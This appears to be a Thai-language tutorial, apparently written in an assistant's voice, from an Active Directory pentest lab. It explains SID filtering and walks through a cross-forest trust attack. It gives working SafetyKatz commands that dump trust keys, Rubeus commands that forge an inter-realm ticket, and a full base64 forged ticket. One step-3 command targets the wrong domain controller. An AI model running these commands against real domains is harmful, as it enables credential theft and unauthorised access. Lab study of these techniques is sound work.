# Cross Trust Attack กลุ่มที่ 2 — ข้าม Forest

---

## ก่อนอื่นต้องเข้าใจความต่างจากกลุ่มที่ 1

---

## กลุ่มที่ 1 vs กลุ่มที่ 2

```
กลุ่มที่ 1 (Child → Parent)
→ อยู่ใน Forest เดียวกัน
→ ใช้ sIDHistory ได้
→ ได้สิทธิ์ Enterprise Admin เลย!

กลุ่มที่ 2 (Cross Forest)
→ ต่าง Forest กัน
→ ใช้ sIDHistory ไม่ได้!
→ ได้แค่สิทธิ์ที่ Trust อนุญาตเท่านั้น
```

---

## ทำไม sIDHistory ใช้ไม่ได้ข้าม Forest?

เพราะ Windows มีระบบป้องกันชื่อ **SID Filtering** ครับ

```
ภายใน Forest เดียวกัน → เชื่อถือ sIDHistory
ข้าม Forest            → SID Filtering บล็อก sIDHistory ทันที!
```

เปรียบเหมือน

```
ภายในบริษัทเดียวกัน  → บัตรพนักงานเก่าใช้ได้
ข้ามไปบริษัทอื่น     → บัตรพนักงานเก่าใช้ไม่ได้เลย
                        ต้องแสดงบัตรที่บริษัทนั้นยอมรับเท่านั้น
```

---

## Forest ในแล็บนี้

```
moneycorp.local
    └── dollarcorp.moneycorp.local  ← เราอยู่ตรงนี้
    
eurocorp.local                      ← เป้าหมาย
    └── eu.eurocorp.local
            └── eu-sql
```

มี External Trust ระหว่าง dollarcorp และ eurocorp ครับ

---

## เป้าหมายของกลุ่มที่ 2

```
ไม่ใช่การได้ DA ของ eurocorp ครับ!

แต่คือ → เข้าถึง SharedwithDCorp Share 
          บน DC ของ eurocorp.local
```

---

## ขั้นตอนการโจมตี

**ขั้นที่ 1 — ดึง Trust Key ของ External Trust**

```powershell
SafetyKatz.exe -Command '"lsadump::trust /patch"'
```

หรือ

```powershell
SafetyKatz.exe -Command '"lsadump::lsa /patch"'
```

→ ได้ **NTLM Hash ของ External Trust Key** มาครับ

---

**ขั้นที่ 2 — Forge Inter-realm TGT**

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver /service:krbtgt/EUROCORP.LOCAL /rc4:8dcfee918b47ef114e831d49b53b7704 /domain:eurocorp.local /sid:S-1-5-21-719815819-3726368948-3917688648 /sids:S-1-5-21-335606122-960912869-3279953914-519 /ldap /user:Administrator /nowrap
```

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver /service:krbtgt/eurocorp.local /domain:eurocorp.local /rc4:8dcfee918b47ef114e831d49b53b7704 /sid:S-1-5-21-719815819-3726368948-3917688648 /ldap /user:Administrator /nowrap
```
ค่าสำคัญครับ

```
/rc4  → NTLM Hash ของ External Trust Key
/sid  → SID ของ dollarcorp
/sids → SID ของ eurocorp ที่ Trust อนุญาต
```

→ ได้ **Forged Ticket** เป็น Base64 มาครับ

---

**ขั้นที่ 3 — เอา Ticket ไปขอเข้าถึง eurocorp**

```powershell
Rubeus.exe asktgs /service:http/mcorp-dc.MONEYCORP.LOCAL /dc:mcorp-dc.MONEYCORP.LOCAL /ptt /ticket:<FORGED TICKET ที่ได้จากขั้นที่ 2>
```

```powershell
C:\AD\Tools> C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args asktgs /service:cifs/eurocorp-dc.eurocorp.local /dc:eurocorp-dc.eurocorp.local /ptt /ticket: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
```

→ เข้าถึง SharedwithDCorp Share บน eurocorp ได้ครับ!

---

## เปรียบเทียบกลุ่มที่ 1 และ 2

```
กลุ่มที่ 1               กลุ่มที่ 2
Trust Key ภายใน Forest   Trust Key ข้าม Forest
ใช้ sIDHistory ได้        SID Filtering บล็อก
ได้ Enterprise Admin      ได้แค่ที่ Trust อนุญาต
```

---

## สรุปง่ายๆ

```
กลุ่มที่ 1 → เหมือนย้ายแผนก แต่ยังอยู่บริษัทเดิม
             บัตรเก่าใช้ได้ → ได้สิทธิ์สูงสุด

กลุ่มที่ 2 → ข้ามไปบริษัทอื่น
             บัตรเก่าใช้ไม่ได้ → ได้แค่ห้องที่เขาอนุญาต
```

---

อยากไปดูกลุ่มที่ 3 MSSQL Database Links ต่อเลยไหมครับ?